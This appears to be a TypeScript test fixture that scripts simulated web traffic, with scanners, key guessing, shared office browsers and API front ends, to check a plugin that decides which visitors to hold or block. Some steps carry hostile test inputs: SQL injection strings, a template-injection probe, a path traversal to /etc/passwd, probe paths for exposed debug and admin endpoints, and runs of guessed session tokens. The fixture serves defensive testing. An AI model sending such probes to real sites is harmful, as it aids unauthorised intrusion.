    ["somebody writes a key down and tries what anybody would", { says: isNotThereYet, steps: [...allOf(0, HERS, { ...PROGRAMMER, "user-agent": "python-requests/2.32" }, WORDS_TO_TRY.map((word) => `/api/v1/${word}`)), [0, HERS, { ...PROGRAMMER, "user-agent": "python-requests/2.32" }, "/api/cart"]] }],
    ["the same without a key, for things by their names", { says: isNotThereYet, steps: [...allOf(0, HERS, TOOLS[0], PACKAGES.map((name) => `/api/packages/${name}`)), [0, HERS, TOOLS[0], "/api/cart"]] }],
    // PHP counts in whole seconds.
    ...[true, false].flatMap((isInHttp) => [0, 1000].flatMap((apart) => [
        [`git asks for twelve things without a sign-in, ${apart} ms after each other, and then with one, where the website ${isInHttp ? "asks for that in the words of HTTP" : "only says no"}`, { says: asksBack(isInHttp), steps: [...REPOSITORIES.map((at) => [apart, HERS, GIT, at]), ...REPOSITORIES.map((at) => [0, HERS, GIT_SIGNED_IN, at]), [HOUR, HERS, GIT, REPOSITORIES[0]]] }],
        [`each with one right after it, ${apart} ms apart, where half are no longer there, and the website ${isInHttp ? "asks in the words of HTTP" : "only says no"}`, { says: asksBack(isInHttp), steps: REPOSITORIES.map((at, nth) => (nth % 2 === 0 ? at.replace("shop", "old") : at)).flatMap((at) => [[apart, HERS, GIT, at], [0, HERS, GIT_SIGNED_IN, at]]) }],
    ])),
    ["whoever never comes back with a sign-in goes through the doors", { says: asksBack(true), steps: [...REPOSITORIES.map((at) => [1000, THERE_TOO, GIT, at]), [10_000, THERE_TOO, GIT, "/team"]] }],
    ["one record after another, each asked for without a sign-in first and with one after that", { says: asksBack(true), steps: Array.from({ length: 14 }, (_, at) => [[1000, HERS, GIT, `/team/issues/${at + 1}`], [0, HERS, GIT_SIGNED_IN, `/team/issues/${at + 1}`]]).flat() }],
    ["a Mac's Finder opens a file server, and looks for its own files in every folder", { says: (_method, target) => [target.includes(".") ? 404 : 207, "application/xml", "<d:multistatus/>"], steps: ["/", "/.DS_Store", "/", "/._.", "/photos/", "/photos/.DS_Store", "/photos/"].map((at) => [0, HERS, FINDER, at, "PROPFIND"]).concat([[0, HERS, FINDER, "/.DS_Store", "OPTIONS"], [0, "192.0.2.54", TOOLS[0], "/.DS_Store"], [0, "192.0.2.54", TOOLS[0], "/"], [0, "192.0.2.55", TOOLS[0], "/.DS_Store", "HEAD"], [0, "192.0.2.55", TOOLS[0], "/", "PROPFIND"]]) }],
    // A front end on a server of its own: a system behind the website that is given to nobody without a key, in the address, in a header of its own, or as a token.
    // PHP asks the website no more than twenty things a minute on account of whoever is held.
    ...[false, true].flatMap((isOpen) => Object.entries({ "in the address": (key) => [`?key=${key}`, {}], "in a header that the system named itself": (key) => ["", { "xc-token": key }], "as a token": (key) => ["", { authorization: `Bearer ${key}` }], "in the address, by an app": (key) => [`?key=${key}`, { "user-agent": "GardenShop/2" }] }).flatMap(([where, shows]) => ["right", "made-up"].map((key) => [
        `a front end with ${key === "right" ? "its" : "a made-up"} key ${where}, whose visitors ask for a great deal that is not there${isOpen ? ", as anybody is told" : ""}`,
        { says: givesForAKey(isOpen), steps: Array.from({ length: 4 }, (_, round) => [...WORDS_TO_TRY.map((name) => `/slug/${name}${round === 0 ? "" : `-${letters[round]}`}`), ""]).flat().map((at) => [4000, HERS, { ...FRONT_END, ...shows(key)[1] }, `/api/content/posts${at}${shows(key)[0]}`]) },
    ]))),
    ["the same system, which says of whatever is not there that nobody may see it", { says: (_method, target, headers) => [headers["xc-token"] === "right" && target.endsWith("/list") ? 200 : 403, "application/json", "{}"], steps: [{ "xc-token": "right" }, {}].flatMap((shows, at) => [...allOf(0, `198.51.100.${120 + at}`, { ...FRONT_END, ...shows }, Array.from({ length: 12 }, (_, nth) => `/api/files/${nth % 2 === 0 ? 700 + nth : `button-${letters[nth]}x`}`)), [0, `198.51.100.${120 + at}`, { ...FRONT_END, ...shows }, "/api/files/list"], ...allOf(0, `198.51.100.${120 + at}`, { ...FRONT_END, ...shows }, WORDS_TO_TRY.map((name) => `/api/${name}`)), [0, `198.51.100.${120 + at}`, { ...FRONT_END, ...shows }, "/api/files/list"]]) }],
    ["a front end without any key, in front of things that everybody may read, whose visitors ask for what is gone", { says: hasSomeOf, steps: [...allOf(0, HERS, FRONT_END, ["/api/products/oak-chair", "/api/products/blue-lamp", "/api/products/desk-2"]), ...WORDS_TO_TRY.flatMap((name) => [[0, HERS, FRONT_END, `/api/products/${name}`], [0, "198.51.100.8", browsers(), `/api/products/${name}`]]), [0, HERS, FRONT_END, "/api/orders", "POST"], ...allOf(0, THERE_TOO, FRONT_END, WORDS_TO_TRY.map((name) => `/api/${name}`)), [0, THERE_TOO, FRONT_END, "/api/products/desk"]] }],
    ["two things in a folder are none yet, and one that is given for a sign-in is none for everybody", { says: hasSomeOf, steps: [...allOf(0, HERS, FRONT_END, ["/api/products/oak-chair", "/api/products/blue-lamp", "/api/products/blue-lamp"]), [0, HERS, { ...FRONT_END, cookie: "session=1" }, "/api/products/desk"], ...allOf(0, HERS, FRONT_END, WORDS_TO_TRY.map((name) => `/api/products/${name}`)), [0, HERS, FRONT_END, "/api/products/desk"]] }],
    ["articles that are called like places for staff, and like something worth stealing, on a shelf and where there is none", { says: hasSomeOf, steps: [...["red-bike", "blue-lamp", "desk-2"].map((name, at) => [1000, `198.51.100.${130 + at}`, OPENS_A_PAGE, `/api/blog/${name}`]), ...["/api/blog", "/api/shop"].flatMap((folder, at) => [FRONT_END, OPENS_A_PAGE].flatMap((looks, which) => ["internal", "private", "admin/users", "debug", "backups"].flatMap((name, nth) => [[1000, `198.51.100.${140 + 10 * at + 5 * which + nth}`, looks, `${folder}/${name}`], [0, `198.51.100.${140 + 10 * at + 5 * which + nth}`, looks, "/api/blog/desk"]])))] }],
    // Many a company gives all of its people the very same browser.
    ["a colleague with the very same browser is let go by a sign-in of their own", { says: knowsThem, steps: [[0, "192.0.2.82", colleague("ana"), "/api/me"], ...allOf(1000, "192.0.2.82", colleague("luis"), PIECES), ...["luis", "ana", "ana", "luis", "eva"].map((name) => [1000, "192.0.2.82", colleague(name), "/api/me"]), [0, "192.0.2.82", colleague("ana"), "/pricing?x=1"], [0, "192.0.2.82", colleague("luis"), "/pricing?x=1"]] }],
    ["by one that the website knows, and at an address that is for those who are signed in", { says: knowsThem, steps: [...allOf(1000, "192.0.2.82", colleague("luis"), PIECES), ...["/pricing", "/api/news", "/account", "/account/orders"].flatMap((at) => [[1000, "192.0.2.82", colleague("made-up"), at], [1000, "192.0.2.82", browsers(), at]]), [0, "192.0.2.82", colleague("ana"), "/pricing"], [0, "192.0.2.82", colleague("ana"), "/account"], [0, "192.0.2.82", colleague("ana"), "/pricing"]] }],
    ["five times in an hour, while the other goes on", { says: knowsThem, steps: Array.from({ length: 8 }, (_, round) => [...allOf(1000, "192.0.2.82", colleague("luis"), PIECES.map((at) => `${at}${letters[round]}`)), [0, "192.0.2.82", colleague("luis"), "/api/me"], [0, "192.0.2.82", colleague("ana"), "/api/me"], [0, "192.0.2.82", colleague("ana"), "/pricing"]]).flat() }],
    ["nobody who was held for a trick", { says: knowsThem, steps: [...TRICKS.slice(0, 3).map((trick) => [0, "192.0.2.82", colleague("luis"), `/pricing?id=${inQuery(trick)}`]), [0, "192.0.2.82", colleague("ana"), "/api/me"], [0, "192.0.2.82", colleague("ana"), "/pricing"]] }],
    ...Object.entries({ "for what is not there": PIECES.slice(0, 6), "for what is called like something worth stealing": WORDS_TO_TRY.slice(0, 6).map((name) => `/api/${name}`) }).map(([why, tries]) => [`a program that is held ${why}, and shows a sign-in only then`, { says: knowsThem, steps: [{ cookie: "session=of-ana" }, { authorization: "Bearer of-ana" }, { authorization: "Bearer made-up" }].flatMap((shows, at) => [...allOf(0, `198.51.100.${160 + at}`, TOOLS[0], tries), ...["/api/me", "/api/me", "/api/news"].map((to) => [0, `198.51.100.${160 + at}`, { ...TOOLS[0], ...shows }, to]), [0, `198.51.100.${160 + at}`, TOOLS[0], "/api/news"]]) }]),
    ["the same where it has signed in with a name and a password", { says: knowsThem, steps: [[0, HERS, { ...TOOLS[0], ...JSON_SENT }, "/api/login", "POST", '{"email":"ana@mail.net","password":"x"}'], ...allOf(0, HERS, TOOLS[0], PIECES.slice(0, 6)), ...["/api/me", "/api/news"].map((to) => [0, HERS, { ...TOOLS[0], authorization: "Bearer of-ana" }, to])] }],
    ["one that is only held because something hunts beside it", { says: knowsThem, steps: [...allOf(0, HERS, TOOLS[1], WORDS_TO_TRY.slice(0, 6).map((name) => `/api/${name}`)), ...[{ cookie: "session=of-ana" }, { authorization: "Bearer made-up" }, {}].flatMap((shows, at) => ["/api/me", "/api/news"].map((to) => [0, HERS, { "user-agent": `Stock/${at}`, ...shows }, to]))] }],
    ["nobody of an office is held for longer than the website was broken", { says: mishaps, steps: [0, 5, 4, 6, 15].flatMap((minutes, round) => Array.from({ length: 8 }, (_, person) => MANY_PARTS.map((at, nth) => [person + nth === 0 ? minutes * 60_000 : 100, "192.0.2.70", browsers({ cookie: `session=of-${person}${round === 1 && person < 6 ? `; ${BROKEN}` : ""}` }), at])).flat()) }],
    ["whoever was answered as they should be is not held for what the others there were refused", { says: mishaps, steps: [...Array.from({ length: 60 }, (_, at) => [1000, "192.0.2.74", inOffice(at % 6, at % 6 < 4 ? BROKEN : ""), at % 6 < 4 ? `/api/part-${word(at)}` : "/api/news"]), ...Array.from({ length: 6 }, (_, person) => [0, "192.0.2.74", inOffice(person), "/api/news"])] }],
    ["what was there for a partner last month is there no more", { says: (_method, target, headers) => [headers.cookie?.includes("_ga=after") ? 404 : 200, "application/json", '{"ok":true}'], steps: [...allOf(0, "198.51.100.9", { ...FRONT_END, authorization: "Bearer good" }, PARTS), ...[20, 9, 4].flatMap((days, at) => [...allOf(days * 24 * HOUR, `192.0.2.${10 + at}`, LOW(at, "; _ga=after"), PARTS), [0, `192.0.2.${10 + at}`, LOW(at), "/api/cart"]])] }],
    ...Object.entries({ "a person's browser": [browserOf, browsers({ cookie: "session=good" }), MANY_PARTS], "a program": [programOf, TOOLS[0], PARTS] }).flatMap(([what, [nameOf, looks, parts]]) => [["for what a broken version refused it", true], ["for something it did", false]].map(([why, isLight]) => [
        `${what} is on the first list ${why}`,
        { says: mishaps, held: [nameOf("192.0.2.71", looks)], light: isLight ? [nameOf("192.0.2.71", looks)] : [], steps: [[0, "192.0.2.71", looks, "/api/news"], ...allOf(1000, "192.0.2.71", { ...looks, cookie: `${looks.cookie ?? "a=b"}; ${BROKEN}` }, parts), [0, "192.0.2.71", looks, "/api/news"]] },
    ])),
    ["on a list that comes later it stays held, until it signs in", { says: mishaps, ttl: 60, light: [browserOf("192.0.2.71", browsers())], steps: [[0, "192.0.2.71", browsers(), "/api/news"], [120_000, "192.0.2.71", browsers(), "/api/news", "GET", null, [browserOf("192.0.2.71", browsers())]], [0, "192.0.2.71", browsers(), "/pricing"], [0, "192.0.2.71", { ...browsers(), ...JSON_SENT }, "/api/login", "POST", '{"email":"ana@mail.net","password":"x"}'], [0, "192.0.2.71", browsers(), "/api/news"]] }],
    // The newest rounds of plugin/test/found.test.ts.
    ...["/api/blog", "/api", "/content/pages"].map((folder) => [`a front end without any key whose very first visitor goes to a place for staff, ${folder}`, { says: ownsAShop, steps: Array.from({ length: 5 }, (_, hour) => STAFFS_PLACES.slice(0, 4 + hour).flatMap((word) => [[1000, HERS, FRONT_END, `${folder}/${word}`], ...["/api/products?slug=ash-table", "/api/products?slug=oak-chair", "/api/blog/spring", "/api/menu"].map((at) => [1000, HERS, FRONT_END, at]), [1000, HERS, { ...FRONT_END, ...JSON_SENT }, "/api/orders", "POST", AN_ORDER]])).flat().concat([[1000, HERS, { ...FRONT_END, ...JSON_SENT }, "/api/orders", "POST", A_TRICK_IN_IT], [1000, HERS, FRONT_END, "/api/menu"]]) }]),
    ["the same at night, with a scanner behind it and nobody else", { says: ownsAShop, steps: [...allOf(1000, HERS, FRONT_END, Array.from({ length: 30 }, (_, at) => `/api/products?slug=thing-${at}`)), ...STAFFS_PLACES.map((word, at) => [at === 0 ? 5 * HOUR : 1000, HERS, FRONT_END, `/api/blog/${word}`]), [1000, HERS, FRONT_END, "/api/menu"], [1000, HERS, { ...FRONT_END, ...JSON_SENT }, "/api/orders", "POST", AN_ORDER]] }],
    ["one that has read a page is none", { says: ownsAShop, steps: [TOOLS[1], APP].flatMap((looks, at) => ["/", "/api/products", "/api/blog/admin", "/api/products", "/api/menu"].map((to) => [1000, `192.0.2.${200 + at}`, looks, to])) }],
    ["nor one that was given a sign-in for a name and a password a moment ago", { says: ownsAShop, steps: [[1000, HERS, { ...FRONT_END, ...JSON_SENT }, "/api/login", "POST", '{"email":"ana@mail.net","password":"x"}'], ...allOf(1000, HERS, FRONT_END, ["/api/menu", "/api/products", "/api/menu", ...STAFFS_PLACES.slice(0, 8).flatMap((word) => [`/api/${word}`, "/api/menu"])])] }],
    ...[["goes by one name", () => "node"], ["goes by another name each time", (nth) => `agent-${letters[nth]}/1.0`]].map(([how, name]) => [`something that is given little of what it asks for is none, and ${how}`, { says: ownsAShop, steps: ["actuator", "heapdump", "adminer", "horizon", "telescope", "jolokia", "kibana", "jenkins", "grafana", "nagios", "phpinfo", "solr", "swagger", "graphiql", "metrics", "trace", "dump", "env", "beans", "mappings"].map((word, nth) => [1000, HERS, { "user-agent": name(nth), accept: "*/*" }, `/api/${word}`]) }]),
    ...[["is given data", [FRONT_END, APP], "/api/products"], ["reads the website's pages", [TOOLS[1]], "/"]].flatMap(([what, all, first]) => all.map((looks, at) => [`something that ${what} hands on tricks, and then words, ${at}`, { says: ownsAShop, steps: [[1000, HERS, looks, first], [1000, HERS, looks, `/api/search?q=${inQuery("chair (oak) = ?")}`], ...Array.from({ length: 6 }, (_, nth) => [[1000, HERS, looks, `/api/search?q=${inQuery(`${nth}' OR '${nth}'='${nth}`)}`], [1000, HERS, looks, first]]).flat(), ...[...PEOPLES_WORDS, "chair (oak) = ?", "a'||'b", "chair--", "<b>chair</b>", "%27", "{{7*7}}", "../chair"].map((words) => [1000, HERS, looks, `/api/search?q=${inQuery(words)}`]), ...['filter={"status":{"_eq":"published"}}', "$filter=Status eq 'published'", "filters[status][$eq]=published&populate=*", "where[price][lt]=50", "filters[slug][$eq]=a(b)", `id=${inQuery("(7)")}`].map((asked) => [1000, HERS, looks, `/api/things?${encodeURI(asked).replaceAll("%25", "%")}`]), [1000, HERS, looks, `/graphql?query=${inQuery("{ products(first: 3) { title } }")}`], [1000, HERS, looks, "/api/things/a(b)"], [61 * 60_000, HERS, looks, first], [1000, HERS, looks, `/api/search?q=${inQuery("chair (oak) = ?")}`]] }])),
    ...[["", { authorization: `Bearer ${A_KEY}` }], ["", { "xc-token": A_KEY }], [`?access_token=${A_KEY}`, {}]].map(([query, shows], at) => [`a partner is told it may not have what is not there, a hundred times, and then makes it, ${at}`, { says: (method) => [method === "POST" ? 200 : 403, "application/json", "{}"], steps: [...Array.from({ length: 100 }, (_, nth) => [1000, HERS, { ...FRONT_END, ...shows }, `/items/orders/${5001 + nth}${query}`]), ...Array.from({ length: 30 }, () => [1000, HERS, { ...FRONT_END, ...shows }, `/items/orders${query}`, "POST"])] }]),
    ["the same with a sign-in that a name and a password were given for a moment ago", { says: (method) => [method === "POST" ? 200 : 403, "application/json", "{}"], steps: [[0, HERS, { ...FRONT_END, ...JSON_SENT }, "/api/login", "POST", '{"email":"ana@mail.net","password":"x"}'], ...Array.from({ length: 20 }, (_, nth) => [1000, HERS, { ...FRONT_END, authorization: "Bearer of-luis" }, `/api/orders/${5001 + nth}`])] }],
    ...["right", "wrong"].map((key) => [`a system with the ${key} key that is held for what is not there, at whatever address, and whatever it does`, { says: takesAKey, steps: [0, 1].flatMap(() => [...STAFFS_PLACES.map((word) => [1000, HERS, { ...FRONT_END, authorization: `Bearer ${key}` }, `/api/${word}`]), [1000, HERS, { ...FRONT_END, authorization: `Bearer ${key}` }, "/api/orders?page=2&status=open"], ...STAFFS_PLACES.map((word) => [1000, HERS, { ...FRONT_END, authorization: `Bearer ${key}` }, `/api/${word}`]), [1000, HERS, { ...FRONT_END, ...JSON_SENT, authorization: `Bearer ${key}` }, "/api/orders", "POST", AN_ORDER]]).concat(Array.from({ length: 30 }, () => [1000, HERS, { ...FRONT_END, authorization: `Bearer ${key}` }, "/api/orders"]), [[1000, HERS, { ...FRONT_END, ...JSON_SENT, authorization: `Bearer ${key}` }, "/api/orders", "POST", A_TRICK_IN_IT]]) }]),
    ["five hundred sign-ins one after the other, in a browser's shape", { says: () => [401, "application/json", "{}"], steps: Array.from({ length: 1040 }, (_, at) => [at % 2 === 0 ? 1000 : 0, HERS, browsers({ cookie: `session=guess-${at}` }), "/api/me"]).slice(0, 1010) }],
    ...[["in Node", FRONT_END], ["on a phone", { "user-agent": "GardenApp/3 CFNetwork/1568.200.51 Darwin/24.1.0" }], ["on a web page", browsers()]].flatMap(([how, looks]) => [["_SessionToken", "a key"], ["password", "a password"]].map(([name, what]) => [`an app ${how} whose library sends every question with POST, and ${what} in it`, { says: (_method, target) => [/gone/.test(target) ? 404 : 200, "application/json", "{}"], steps: [...Array.from({ length: 20 }, (_, gone) => [1000, HERS, { ...looks, "content-type": "text/plain" }, `/parse/classes/Post/gone${letters[gone]}Xyz`, "POST", JSON.stringify({ _method: "GET", _ApplicationId: "garden", [name]: "r:0f8e7d6c5b4a39281706" })]), [1000, HERS, { ...looks, "content-type": "text/plain" }, "/parse/classes/Post", "POST", JSON.stringify({ _method: "GET", _ApplicationId: "garden" })]] }])),
    ...[["/api/posts/", FRONT_END], ["/items/posts/", FRONT_END], ["/wp-json/wp/v2/posts?slug=", FRONT_END], ["/items/posts/", APP], ["/items/posts/", TOOLS[1]]].map(([way, looks], nth) => [`a front end that has a page for every name, and hands on whatever a scanner tries there, ${nth}`, { says: hasThese, steps: [[1000, HERS, looks, `${way}spring`], ...TRIED_AS_NAMES.flatMap((name) => [[1000, HERS, looks, way + inQuery(name)], ...LIST_OF_NAMES.map((one) => [1000, HERS, looks, way + one]), [1000, HERS, { ...looks, ...JSON_SENT }, "/api/orders", "POST", '{"name":"Ana"}']]), [1000, HERS, looks, `${way}${inQuery("../../etc/passwd")}`]] }]),
    ...[["/api/bouquets/", FRONT_END], ["/api/bouquets/", APP], ["/bouquets/", FRONT_END]].map(([folder, looks], at) => [`one in front of a folder with a name that nobody thought of, whose visitors follow many dead links, ${at}`, { says: (method, target) => [method === "POST" ? (target === "/api/guest-orders" ? 200 : 404) : /\/(?:roses|tulips|lilies|daisies)$/.test(target) ? 200 : 404, "application/json", '{"ok":true}'], steps: [...allOf(1000, HERS, looks, ["roses", "tulips", "lilies", "daisies"].map((name) => folder + name)), [1000, HERS, { ...looks, ...JSON_SENT }, "/api/guest-orders", "POST", '{"name":"Ana"}'], ...Array.from({ length: 60 }, (_, nth) => [[1000, HERS, looks, `${folder}${["admin", "offer", "news", "sale"][nth % 4]}${letters[Math.floor(nth / 4)]}`], [1000, HERS, looks, `${folder}${["roses", "tulips", "lilies", "daisies"][nth % 4]}`], [1000, HERS, { ...looks, ...JSON_SENT }, "/api/guest-orders", "POST", '{"name":"Ana"}'], [1000, HERS, { ...looks, ...JSON_SENT }, "/api/other-orders", "POST", '{"name":"Ana"}']]).flat()] }]),
    ["what one of them was given is known to work for the other", { says: (method, target) => [method === "POST" ? (target === "/api/guest-orders" ? 200 : 404) : target === "/api/menu" || target === "/api/prices" ? 200 : 404, "application/json", '{"ok":true}'], steps: [[1000, "192.0.2.240", browsers(), "/api/prices"], [1000, "192.0.2.240", { ...browsers(), ...JSON_SENT }, "/api/guest-orders", "POST", '{"name":"Ana"}'], ...allOf(1000, HERS, FRONT_END, ["/api/menu", "/api/menu", "/api/menu", ...Array.from({ length: 25 }, (_, nth) => `/api/hidden${twoLetters(nth)}`), "/api/menu", "/api/prices", "/api/others"]), ...["/api/other-orders", "/api/other-orders", "/api/other-orders", "/api/other-orders", "/api/guest-orders", "/api/prices", "/api/prices"].map((at) => [1000, HERS, { ...FRONT_END, ...JSON_SENT }, at, "POST", '{"name":"Ana"}'])] }],
    ...[["what is under the API", (nth) => `/api/hidden${twoLetters(nth)}`, "/api/menu"], ["what stands beside something that is there", (nth) => `/api/shop/hidden${twoLetters(nth)}`, "/api/shop/oak-chair"], ["orders", (nth) => `/api/orders/${7001 + nth}`], ["documents", (nth) => `/api/documents/${7001 + nth}`], ["articles, which are there for everybody", (nth) => `/api/articles/${7001 + nth}`]].flatMap(([what, at, between]) => [FRONT_END, APP].map((looks) => [`a script that looks like a front end goes through ${what}, ${looks["user-agent"]}`, { says: hasEachFifth, steps: Array.from({ length: 150 }, (_, nth) => [[1000, HERS, looks, at(nth)], ...(between === undefined ? [] : [[0, HERS, looks, between]])]).flat() }])),
    ["one that is held for names goes through orders after that, and one is told that it may not", { says: (method, target) => (target.startsWith("/api/theirs") ? [403, "application/json", "{}"] : hasEachFifth(method, target)), steps: [["/api/orders/", (nth) => `/api/orders/${7000 + nth}`], ["/api/theirs/", (nth) => `/api/theirs-${twoLetters(nth)}`], ["/api/articles/", (nth) => `/api/articles/${7000 + nth}`]].flatMap(([, at], nth) => [...allOf(1000, `192.0.2.${210 + nth}`, FRONT_END, ["/api/menu", "/api/menu", "/api/menu", ...STAFFS_PLACES.slice(0, 6).map((word) => `/api/blog/${word}`), "/api/menu"]), ...allOf(1000, `192.0.2.${210 + nth}`, FRONT_END, Array.from({ length: 30 }, (_, one) => at(one))), [1000, `192.0.2.${210 + nth}`, FRONT_END, "/api/menu"]]) }],
    ...[62, 15].flatMap((minutes) => [FRONT_END, APP].map((looks) => [`twenty names, ${minutes} minutes of nothing, and twenty more, ${looks["user-agent"]}`, { says: (_method, target) => [target === "/api/menu" ? 200 : 404, "application/json", '{"ok":true}'], steps: Array.from({ length: 60 }, (_, nth) => [[nth === 19 || nth === 41 ? minutes * 60_000 : 1000, HERS, looks, `/api/hidden${twoLetters(nth)}`], [1000, HERS, looks, "/api/menu"], [0, HERS, looks, "/api/menu"]]).flat() }])),
    ...[["shows nothing", {}], ["shows a key", { authorization: "Bearer right" }]].map(([how, shows]) => [`somebody is told that they may not have what stands beside something that is there, and ${how}`, { says: saysMayNot, steps: [[1000, HERS, { ...FRONT_END, ...shows }, "/items/posts/spring"], ...STAFFS_PLACES.flatMap((word) => [[1000, HERS, { ...FRONT_END, ...shows }, `/items/posts/${word}`], [1000, HERS, { ...FRONT_END, ...shows }, "/api/menu"]])] }]),
    ["forty people with the same app on one mobile network, whose sign-ins the website has forgotten", { says: (method) => [method === "POST" ? 200 : 401, "application/json", "{}"], steps: [...Array.from({ length: 3 }, () => Array.from({ length: 40 }, (_, person) => [1000, HERS, { ...APP, cookie: "", authorization: `Bearer of-${person}` }, "/api/me"])).flat(), ...Array.from({ length: 40 }, () => [1000, HERS, { ...APP, cookie: "", ...JSON_SENT }, "/api/login", "POST", '{"email":"ana@mail.net","password":"x"}'])] }],
    ["one name after the other with a password in an app's name, and one key after the other of something that is run by hand", { says: (_method, target) => [target === "/" ? 200 : 401, "application/json", "{}"], steps: [(nth) => ({ ...APP, cookie: "", authorization: `Basic ${Buffer.from(`ana:${nth}`).toString("base64")}` }), (nth) => ({ ...TOOLS[0], authorization: `Bearer made-up-${nth}` }), (nth) => ({ ...FRONT_END, authorization: `Bearer made-up-${nth}` })].flatMap((made, how) => [...Array.from({ length: 14 }, (_, nth) => [1000, `192.0.2.${215 + how}`, made(nth), "/api/me"]), [1000, `192.0.2.${215 + how}`, made(99), "/"]]) }],
    ["one made-up key after another: hundreds of an app's", { says: (method) => [method === "POST" ? 200 : 401, "application/json", "{}"], steps: [...Array.from({ length: 502 }, (_, nth) => [1000, HERS, { ...APP, cookie: "", authorization: `Bearer guess-${nth}` }, ["/api/me", "/api/cart", "/api/orders"][nth % 3]]), [1000, HERS, { ...APP, cookie: "", ...JSON_SENT }, "/api/login", "POST", '{"email":"ana@mail.net","password":"x"}']] }],
    ["one made-up key after another of somebody who is held already for what is not there", { says: takesAKey, steps: [FRONT_END, TOOLS[1]].flatMap((looks, how) => [...allOf(1000, `192.0.2.${218 + how}`, { ...looks, authorization: "Bearer wrong" }, STAFFS_PLACES.map((word) => `/api/${word}`)), ...Array.from({ length: 30 }, (_, nth) => [1000, `192.0.2.${218 + how}`, { ...looks, authorization: `Bearer guess-${nth}` }, "/api/orders"]), [1000, `192.0.2.${218 + how}`, { ...looks, authorization: "Bearer right" }, "/api/orders"]]) }],
    ["whoever is turned away from a list of people asks for it with POST, again and again, which is no try to sign in", { doors: SETTLED, says: () => [200, "application/json", JSON.stringify(Array.from({ length: 30 }, (_, id) => ({ id, name: `Person ${id}`, email: `person.${id}@mail-${id % 7}.com` })))], steps: ["/api/customers/search", "/api/search", "/api/orders"].flatMap((at, nth) => [TOOLS[0], FRONT_END, APP, browsers()].flatMap((looks, how) => Array.from({ length: 7 }, () => [1000, `192.0.2.${220 + 4 * nth + how}`, { ...looks, ...JSON_SENT }, at, "POST", '{"query":"a"}']))) }],
    ...[["follows a dead link", "/api/last-years-report"], ["shows a sign-in that ran out", "/api/me"]].flatMap(([what, at]) => ["new", "same"].map((which) => [`an office of which one person was held: the next one there ${what}, in ${which === "new" ? "another" : "the same"} browser`, { says: (_method, target, headers) => (target === "/api/me" ? [/of-(?:ana|luis)/.test(headers.cookie ?? "") ? 200 : 401, "application/json", "{}"] : [/part|report/.test(target) ? 404 : 200, "application/json", "{}"]), steps: [...[0, 1, 2].map((person) => [1000, HERS, browsers({ "user-agent": `${CHROME} v${person}`, cookie: "session=of-ana" }), "/api/me"]), ...allOf(1000, HERS, browsers({ "user-agent": `${CHROME} v0`, cookie: "session=of-luis" }), Array.from({ length: 45 }, (_, part) => `/api/part-${twoLetters(part)}`)), [1000, HERS, browsers({ "user-agent": `${CHROME} v${which === "new" ? 1 : 0}`, cookie: "session=of-eva" }), at], ...[0, 5, 20].flatMap((minutes) => [1, 2, 3].map((person) => [minutes * 20_000, HERS, browsers({ "user-agent": `${CHROME} v${person}`, cookie: `session=new-${person}` }), "/pricing?x=1"]))] }])),
    ...[20, 505].map((many) => [`somebody in a browser who is held shows ${many} sign-ins that are made up, and then one that is right`, { says: knowsThem, steps: [...allOf(0, HERS, browsers({ cookie: "session=of-luis" }), PIECES), ...Array.from({ length: many }, (_, nth) => [1000, HERS, browsers({ cookie: `session=guess-${nth}` }), "/api/me"]), [1000, HERS, browsers({ cookie: "session=of-ana" }), "/api/me"], [1000, HERS, browsers({ cookie: "session=of-ana" }), "/pricing"]] }]),
    ["one that is held with its own key tries others, and comes back with its own", { says: takesAKey, steps: [5, 12].flatMap((many, how) => [...allOf(1000, `192.0.2.${230 + how}`, { ...FRONT_END, authorization: "Bearer right" }, STAFFS_PLACES.map((word) => `/api/${word}`)), ...Array.from({ length: many }, (_, nth) => [1000, `192.0.2.${230 + how}`, { ...FRONT_END, authorization: `Bearer guess-${nth}` }, "/api/orders"]), [1000, `192.0.2.${230 + how}`, { ...FRONT_END, authorization: "Bearer right" }, "/api/orders?page=2"]]) }],
    // Of each as many are given as it takes to be held and still be one that is given most of what it asks for.
    ...[["shows nothing", {}, 5], ["shows a key", { authorization: "Bearer right" }, 10]].map(([how, shows, many]) => [`one that is held is told that it may not have what stands beside something that is there, and ${how}`, { says: (_method, target) => [target.startsWith("/items/") ? (target.endsWith("/spring") ? 200 : 403) : STAFFS_PLACES.some((word) => target === `/api/${word}`) ? 404 : 200, "application/json", "{}"], steps: allOf(1000, HERS, { ...FRONT_END, ...shows }, ["/items/posts/spring", ...["menu", "prices", "stores", "hours", "news", "offers", "tips"].slice(0, many - 3).map((word) => `/api/${word}`), ...ANYBODY_TRIES.slice(0, many).map((word) => `/api/${word}`), ...ANYBODY_TRIES.slice(0, 4).map((word) => `/items/posts/${word}`), "/api/fresh", "/api/fresher"]) }]),
    ["a system is held for very many names, and then the website is seen to take its key from another of its servers: it may send something new", { says: (_method, target, headers) => [STAFFS_PLACES.some((word) => target === `/api/${word}`) ? 404 : headers.authorization === "Bearer right" ? 200 : 401, "application/json", "{}"], steps: ["right", "wrong"].flatMap((key, how) => { const [looks, one, other] = [{ ...FRONT_END, authorization: `Bearer ${key}` }, `192.0.2.${232 + how}`, `198.51.100.${232 + how}`]; return [[1000, "192.0.2.231", TOOLS[0], "/api/orders"], ...allOf(1000, one, looks, ANYBODY_TRIES.map((word) => `/api/${word}`)), ...allOf(1000, other, looks, ["/api/orders", "/api/orders"]), ...["/api/new-orders", "/api/new-orders", "/api/newer-orders"].map((at) => [1000, one, { ...looks, ...JSON_SENT }, at, "POST", AN_ORDER]), [1000, one, { ...looks, ...JSON_SENT }, "/api/newest-orders", "POST", A_TRICK_IN_IT]]; }) }],
    ["each of eight colleagues with the very same browser comes back by their own sign-in", { says: knowsThem, steps: Array.from({ length: 8 }, (_, round) => [...allOf(1000, "192.0.2.82", browsers({ cookie: "session=of-luis" }), PIECES.map((at) => `${at}${letters[round]}`)), [11_000, "192.0.2.82", browsers({ cookie: `session=of-ana; basket=${round}` }), "/api/me"], [0, "192.0.2.82", browsers({ cookie: `session=of-ana; basket=${round}` }), "/pricing"]]).flat() }],
